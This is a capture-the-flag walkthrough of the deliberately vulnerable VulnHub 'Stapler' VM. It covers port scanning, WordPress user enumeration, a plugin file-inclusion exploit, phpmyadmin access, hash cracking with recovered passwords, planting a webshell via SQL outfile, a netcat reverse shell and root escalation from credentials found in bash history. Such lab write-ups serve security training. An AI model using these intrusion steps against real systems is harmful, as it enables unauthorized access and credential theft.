# Stapler Walkthrough
***
## Description:
```
+---------------------------------------------------------+
|                                                         |
|                                  __..--''\              |
|                          __..--''         \             |
|                  __..--''          __..--''             |
|          __..--''          __..--''       |             |
|          \ o        __..--''____....----""              |
|           \__..--''\                                    |
|           |         \                                   |
|          +----------------------------------+           |
|          +----------------------------------+           |
|                                                         |
+- - - - - - - - - - - - - -|- - - - - - - - - - - - - - -+
|                                                         |
| + Average beginner/intermediate VM, only a few twists   |
|   + May find it easy/hard (depends on YOUR background)  |
|   + ...also which way you attack the box                |
|                                                         |
| + It SHOULD work on both VMware and Virtualbox          |
|   + REBOOT the VM if you CHANGE network modes           |
|   + Fusion users, you'll need to retry when importing   |
|                                                         |
| + There are multiple methods to-do this machine         |
|   + At least two (2) paths to get a limited shell       |
|   + At least three (3) ways to get a root access        |
|                                                         |
| + Made for BsidesLondon 2016                            |
|   + Slides: https://download.vulnhub.com/media/stapler/ |
|                                                         |
| + Thanks g0tmi1k, nullmode, rasta_mouse & superkojiman  |
|   + ...and shout-outs to the VulnHub-CTF Team =)        |
|                                                         |
+- - - - - - - - - - - - - - - - - - - - - - - - - - - - -+
|                                                         |
|       --[[~~Enjoy. Have fun. Happy Hacking.~~]]--       |
|                                                         |
+---------------------------------------------------------+
```

## Initial Discovery: 

```
root@Ch33z-plz:~# netdiscover -r 192.168.56.0/24
 Currently scanning: Finished!   |   Screen View: Unique Hosts                 
                                                                               
 8 Captured ARP Req/Rep packets, from 3 hosts.   Total size: 480               
 _____________________________________________________________________________
   IP            At MAC Address     Count     Len  MAC Vendor / Hostname      
 -----------------------------------------------------------------------------
 192.168.56.2    00:50:56:f8:ba:0e      6     360  VMware, Inc.                
 192.168.56.160  00:0c:29:4c:02:01      1      60  VMware, Inc.           
 192.168.56.254  00:50:56:f4:bc:21      1      60  VMware, Inc.  
``` 

```
nmap -sT -Pn -n -vv -sV 192.168.56.160 -p-

Starting Nmap 7.12 ( https://nmap.org ) at 2016-06-11 21:59 EDT
NSE: Loaded 36 scripts for scanning.
Initiating Connect Scan at 21:59
Scanning 192.168.56.160 [65535 ports]
Discovered open port 21/tcp on 192.168.56.160
Discovered open port 22/tcp on 192.168.56.160
Discovered open port 80/tcp on 192.168.56.160
Discovered open port 139/tcp on 192.168.56.160
Discovered open port 3306/tcp on 192.168.56.160
Discovered open port 53/tcp on 192.168.56.160
Connect Scan Timing: About 20.31% done; ETC: 22:00 (0:02:02 remaining)
Discovered open port 12380/tcp on 192.168.56.160
Connect Scan Timing: About 48.79% done; ETC: 22:00 (0:01:04 remaining)
Discovered open port 666/tcp on 192.168.56.160
Completed Connect Scan at 22:00, 104.32s elapsed (65535 total ports)
Initiating Service scan at 22:00
Scanning 8 services on 192.168.56.160
Completed Service scan at 11:29, 18.66s elapsed (8 services on 1 host)
NSE: Script scanning 192.168.56.160.
NSE: Starting runlevel 1 (of 2) scan.
Initiating NSE at 22:00
Completed NSE at 22:01, 3.40s elapsed
NSE: Starting runlevel 2 (of 2) scan.
Initiating NSE at 22:01
Completed NSE at 22:01, 1.04s elapsed
Nmap scan report for 192.168.56.160
Host is up, received user-set (0.0012s latency).
Scanned at 2016-06-11 21:59 22:02:54 EDT for 127s
Not shown: 65523 filtered ports, 4 closed ports
Reason: 65523 no-responses and 4 conn-refused
PORT      STATE SERVICE     REASON  VERSION
21/tcp    open  ftp         syn-ack vsftpd 2.0.8 or later
22/tcp    open  ssh         syn-ack OpenSSH 7.2p2 Ubuntu 4 (Ubuntu Linux; protocol 2.0)
53/tcp    open  domain      syn-ack dnsmasq 2.75
80/tcp    open  http        syn-ack
139/tcp   open  netbios-ssn syn-ack Samba smbd 3.X (workgroup: RED)
666/tcp   open  doom?       syn-ack
3306/tcp  open  mysql       syn-ack MySQL 5.7.12-0ubuntu1
12380/tcp open  http        syn-ack Apache httpd 2.4.18 ((Ubuntu))

```
From the initial results begin to enumerate the services: 
### DNS
```
 dig axfr @192.168.56.160
;; Warning: Message parser reports malformed message packet.

; <<>> DiG 9.9.5-12.1-Debian <<>> axfr @192.168.56.160
; (1 server found)
;; global options: +cmd
.			5	IN	NS	k.root-servers.net.
.			5	IN	NS	a.root-servers.net.
.			5	IN	NS	j.root-servers.net.
.			5	IN	NS	b.root-servers.net.
.			5	IN	NS	i.root-servers.net.
.			5	IN	NS	f.root-servers.net.
.			5	IN	NS	c.root-servers.net.
.			5	IN	NS	g.root-servers.net.
.			5	IN	NS	l.root-servers.net.
.			5	IN	NS	m.root-servers.net.
.			5	IN	NS	e.root-servers.net.
.			5	IN	NS	d.root-servers.net.
.			5	IN	NS	h.root-servers.net.
a.root-servers.net.	5	IN	A	198.41.0.4
a.root-servers.net.	5	IN	AAAA	2001:503:ba3e::2:30
j.root-servers.net.	5	IN	A	192.58.128.30
b.root-servers.net.	5	IN	A	192.228.79.201
b.root-servers.net.	5	IN	AAAA	2001:500:84::b
i.root-servers.net.	5	IN	A	192.36.148.17
i.root-servers.net.	5	IN	AAAA	2001:7fe::53
f.root-servers.net.	5	IN	A	192.5.5.241
c.root-servers.net.	5	IN	A	192.33.4.12
c.root-servers.net.	5	IN	AAAA	2001:500:2::c
g.root-servers.net.	5	IN	A	192.112.36.4
l.root-servers.net.	5	IN	A	199.7.83.42
l.root-servers.net.	5	IN	AAAA	2001:500:9f::42
m.root-servers.net.	5	IN	A	202.12.27.33
;; Query time: 27 msec
;; SERVER: 192.168.56.160#53(192.168.56.160)
;; WHEN: Sat Jun 18 11:41:03 EDT 2016
;; MSG SIZE  rcvd: 512

```
### FTP: 
Discovered that ftp allowed anonymous login, the only thing I found was "note" with an interesting message, keep that in mind of later.

```
ftp 192.168.56.160 
Connected to 192.168.56.160.
220-
220-|-----------------------------------------------------------------------------------------|
220-| Harry, make sure to update the banner when you get a chance to show who has access here |
220-|-----------------------------------------------------------------------------------------|
220-
220 
Name (192.168.56.160:root): anonymous         
331 Please specify the password.
Password:
230 Login successful.
Remote system type is UNIX.
Using binary mode to transfer files.
ftp> ls
200 PORT command successful. Consider using PASV.
150 Here comes the directory listing.
-rw-r--r--    1 0        0             107 Jun 03 23:06 note
226 Directory send OK.
ftp> bin
200 Switching to Binary mode.
ftp> get note
local: note remote: note
200 PORT command successful. Consider using PASV.
150 Opening BINARY mode data connection for note (107 bytes).
226 Transfer complete.
107 bytes received in 0.00 secs (68.5195 kB/s)
ftp> exit
221 Goodbye.
```
```
root@Ch33z-plz:~# cat note
Elly, make sure you update the payload information. Leave it in your FTP account once your are done, John.
```
###HTTP:
Now moving to the web service on port 80, the page presented me with a **404 NOT FOUND Error**. Decided to run 
[[gobuster|https://github.com/OJ/gobuster]] to find any hidden directories, the results didn't present anything useful. 
![](https://raw.githubusercontent.com/wiki/ch33z-plz/Walkthrough/images/port80.png)

```
root@Ch33z-plz:~/gobuster# ./gobuster -u http://192.168.56.160 -w ~/SecLists/Discovery/Web_Content/big.txt 

=====================================================
Gobuster v1.0 (DIR support by OJ Reeves @TheColonial)
              (DNS support by Peleus     @0x42424242)
=====================================================
[+] Mode         : dir
[+] Url/Domain   : http://192.168.56.160/
[+] Threads      : 10
[+] Wordlist     : /root/SecLists/Discovery/Web_Content/big.txt
[+] Status codes : 200,204,301,302,307
=====================================================
/.bashrc (Status: 200)
/.profile (Status: 200)
=====================================================
```
Looking back at my NMAP results and noticed that there was another web service running on port 12380. 

Browsing to the page it presents me with a **Coming Soon** page. gobuster came back with nothing! UGH!!

![](https://raw.githubusercontent.com/wiki/ch33z-plz/Walkthrough/images/12380-http.png)

After while of looking around the different services I decided to try **HTTPS**, finally I got something that looks promising.

![](https://raw.githubusercontent.com/wiki/ch33z-plz/Walkthrough/images/https12380/gobuster/screenshot%202.png)

```
root@Ch33z-plz:~/gobuster# ./gobuster -u https://192.168.56.160:12380 -w ~/SecLists/Discovery/Web_Content/big.txt 

=====================================================
Gobuster v1.0 (DIR support by OJ Reeves @TheColonial)
              (DNS support by Peleus     @0x42424242)
=====================================================
[+] Mode         : dir
[+] Url/Domain   : https://192.168.56.160:12380/
[+] Threads      : 10
[+] Wordlist     : /root/SecLists/Discovery/Web_Content/big.txt
[+] Status codes : 200,204,301,302,307
=====================================================
/announcements (Status: 301)
/javascript (Status: 301)
/phpmyadmin (Status: 301)
/robots.txt (Status: 200)
=====================================================

```

![](https://raw.githubusercontent.com/wiki/ch33z-plz/Walkthrough/images/https12380/gobuster/screenshot%203.png)

Decided to check out the **robots.txt**

The *admin112233* directory presented me with a XSS pop-up and redirected to http://www.xss-payloads.com/, so I decided to check out *blogblog* and I have a WordPress site!!!

### WPSCAN/Wordpress

Running WPSCAN it presented with me with all the user's that were authorized to the WordPress site.
```
wpscan -u https://192.168.56.160:12380/blogblog/ --enumerate u
_______________________________________________________________
        __          _______   _____                  
        \ \        / /  __ \ / ____|                 
         \ \  /\  / /| |__) | (___   ___  __ _ _ __  
          \ \/  \/ / |  ___/ \___ \ / __|/ _` | '_ \ 
           \  /\  /  | |     ____) | (__| (_| | | | |
            \/  \/   |_|    |_____/ \___|\__,_|_| |_|

        WordPress Security Scanner by the WPScan Team 
                       Version 2.9
          Sponsored by Sucuri - https://sucuri.net
   @_WPScan_, @ethicalhack3r, @erwan_lr, pvdl, @_FireFart_
_______________________________________________________________

[+] URL: https://192.168.56.160:12380/blogblog/
[+] Started: Sat Jun 18 14:41:06 2016

[!] The WordPress 'https://192.168.56.160:12380/blogblog/readme.html' file exists exposing a version number
[+] Interesting header: DAVE: Soemthing doesn't look right here
[+] Interesting header: SERVER: Apache/2.4.18 (Ubuntu)
[!] Registration is enabled: https://192.168.56.160:12380/blogblog/wp-login.php?action=register
[+] XML-RPC Interface available under: https://192.168.56.160:12380/blogblog/xmlrpc.php
[!] Upload directory has directory listing enabled: https://192.168.56.160:12380/blogblog/wp-content/uploads/

[+] WordPress version 4.2.1 identified from advanced fingerprinting
[!] 18 vulnerabilities identified from the version number

[!] Title: WordPress 4.1-4.2.1 - Genericons Cross-Site Scripting (XSS)
    Reference: https://wpvulndb.com/vulnerabilities/7979
    Reference: https://codex.wordpress.org/Version_4.2.2
[i] Fixed in: 4.2.2
.......................
.........................
[+] Enumerating usernames ...
[+] Identified the following 10 user/s:
    +----+---------+-----------------+
    | Id | Login   | Name            |
    +----+---------+-----------------+
    | 1  | john    | John Smith      |
    | 2  | elly    | Elly Jones      |
    | 3  | peter   | Peter Parker    |
    | 4  | barry   | Barry Atkins    |
    | 5  | heather | Heather Neville |
    | 6  | garry   | garry           |
    | 7  | harry   | harry           |
    | 8  | scott   | scott           |
    | 9  | kathy   | kathy           |
    | 10 | tim     | tim             |
    +----+---------+-----------------+

``` 
From looking at the Wordpress page it looks like John was the admin of the site so I decided to brute force John's password. 
![](https://raw.githubusercontent.com/wiki/ch33z-plz/Walkthrough/images/https12380/wpscan/screenshot.png)

Logging into the site I attempted to create a plugin to upload to set-up a backdoor but failed due upload since I didn't have any FTP creds, but while doing that I discovered the following plugin **Advanced Video Embed - embed videos or playlists** that was vulnerable to a **[[LFI|https://www.exploit-db.com/exploits/39646/]]**

The Exploit pulled the *wp-config* by default, I was also able to extract the */etc/passwd*..

![](https://raw.githubusercontent.com/wiki/ch33z-plz/Walkthrough/images/https12380/wp-config.php/screenshot.png)
![](https://raw.githubusercontent.com/wiki/ch33z-plz/Walkthrough/images/https12380/exploit=-etc-passwd/screenshot.png)
![](https://raw.githubusercontent.com/wiki/ch33z-plz/Walkthrough/images/https12380/exploit=-etc-passwd/screenshot%203.png)
![](https://raw.githubusercontent.com/wiki/ch33z-plz/Walkthrough/images/https12380/exploit=-etc-passwd/-etc-passwd/screenshot.png)

The **wp-config** present me with creds to the database, remembering from our gobuster output they were running *phpmyadmin*. Was able to log into the site and found the **wp-users** database. I downloaded all the hashes and used hashcat to break crack them..

![](https://raw.githubusercontent.com/wiki/ch33z-plz/Walkthrough/images/https12380/wp-config.php/screenshot%202.png)

```
hashcat -m400 hashes.txt /root/SecLists/Passwords/10_million_password_list_top_1000000.txt Initializing hashcat v2.00 with 1 threads and 32mb segment-size...

Added hashes from file hashes.txt: 16 (16 salts)

garry:$P$BzjfKAHd6N4cHKiugLX.4aLes8PxnZ1:football  
harry:$P$BqV.SQ6OtKhVV7k7h1wqESkMh41buR0:monkey    
scott:$P$BFmSPiDX1fChKRsytp1yp8Jo7RdHeI1:cookie    
tim:$P$BXDR7dLIJczwfuExJdpQqRsNf.9ueN0:thumb     
kathy:$P$BZlxAMnC6ON.PYaurLGrhfBi6TjtcA0:coolgirl  
pam:$P$BuLagypsIJdEuzMkf20XyS5bRm00dQ0:0520      
john:$P$B7889EMq/erHIuZapMB8GEizebcIy9.:incorrect 
heather:$P$Bwd0VpK8hX4aN.rZ14WDdhEIGeJgf10:passphrase
elly:$P$BlumbJRRBit7y50Y17.UPJ/xEgv4my0:ylle      

Input.Mode: Dict (/root/SecLists/Passwords/10_million_password_list_top_1000000.txt)
Index.....: 1/1 (segment), 1000000 (words), 8529118 (bytes)
Recovered.: 9/16 hashes, 9/16 salts
Speed/sec.: 27 plains, 3 words
Progress..: 1000000/1000000 (100.00%)
Running...: 02:23:34:47
Estimated.: --:--:--:--

```
###Shell/Privilege Escalation :

Attempted to uses the credentials that I gathered to see if any user where able to SSH in, but with no success again. From here I figured since I had access to the phpmyadmin database that I could create a database with my own code and use **outfile** to place it into */wp-content/uploads*.

![](https://raw.githubusercontent.com/wiki/ch33z-plz/Walkthrough/images/https12380/backdoor/screenshot.png)

![](https://raw.githubusercontent.com/wiki/ch33z-plz/Walkthrough/images/https12380/backdoor/screenshot%202.png)

AWESOME!!! My file was uploaded to the */wp-content/uploads/*, I check to see what user the webpage was running as, then uploaded netcat to the */tmp/* directory added executable permissions and launched a reverse shell. 

![](https://raw.githubusercontent.com/wiki/ch33z-plz/Walkthrough/images/https12380/backdoor/more/screenshot.png)
![](https://raw.githubusercontent.com/wiki/ch33z-plz/Walkthrough/images/https12380/backdoor/more/screenshot%202.png)
![](https://raw.githubusercontent.com/wiki/ch33z-plz/Walkthrough/images/https12380/shell/screenshot.png)

Well looking around I found some interesting processes running. 

```
www-data@red:/tmp$ ps aux |grep root
ps aux |grep root
..............................
root      1527  0.0  0.2   5720  2840 ?        S    11:59   0:00 /bin/bash /root/python.sh
root      1529  0.0  0.2   5724  2948 ?        S    11:59   0:00 /bin/bash /usr/local/src/nc.sh
root      1531  0.0  0.3   6472  3240 ?        S    11:59   0:00 su -c authbind php -S 0.0.0.0:80 -t /home/www/ &>/dev/null www
root      1540  0.0  0.3   6472  3256 ?        S    11:59   0:00 su -c cd /home/JKanode; python2 -m SimpleHTTPServer 8888 &>/dev/null JKanode
root      1542  0.0  0.1   4748  1444 tty1     Ss+  11:59   0:00 /sbin/agetty --noclear tty1 linux

```
From there I decided to go check out the user *JKanode* home directory, 

```
www-data@red:/home/JKanode$ls -lah 
ls -lah
JKanode:
total 24K
drwxr-xr-x  2 JKanode JKanode 4.0K Jun  5 18:25 .
drwxr-xr-x 32 root    root    4.0K Jun  4 20:13 ..
-rw-r--r--  1 JKanode JKanode  167 Jun  5 18:25 .bash_history
-rw-r--r--  1 JKanode JKanode  220 Sep  1  2015 .bash_logout
-rw-r--r--  1 JKanode JKanode 3.7K Sep  1  2015 .bashrc
-rw-r--r--  1 JKanode JKanode  675 Sep  1  2015 .profile
```
```
www-data@red:/home/JKanode$ cat .bash_history
cat .bash_history
id
whoami
ls -lah
pwd
ps aux
sshpass -p thisimypassword ssh JKanode@localhost
apt-get install sshpass
sshpass -p JZQuyIN5 peter@localhost
ps -ef
top
kill -9 3747
exit
```
Awesome I have SSH credentials, so I decided to test out JKanode's creds first. Once on as JKanode I checked to see if they were a sudo user. He didn't have any sudo permissions so I decided to switch to the user **peter** and checked his permissions. He was a sudo user! Did a **sudo su** and **ROOT!!!**

![](https://raw.githubusercontent.com/wiki/ch33z-plz/Walkthrough/images/priv_esc/bash_history/screenshot%202.png) 

![](https://raw.githubusercontent.com/wiki/ch33z-plz/Walkthrough/images/priv_esc/bash_history/root!/screenshot.png)

![](https://raw.githubusercontent.com/wiki/ch33z-plz/Walkthrough/images/priv_esc/bash_history/root!/screenshot%202.png)



#Thanks!

Very fun VM, this VM reminded me of the boxes that I encountered during OSCP. 
Thank you **g0tmi1k, nullmode, rasta_mouse, superkojiman & vulnhub** for another fun challenge! Look forward to doing Stapler 2




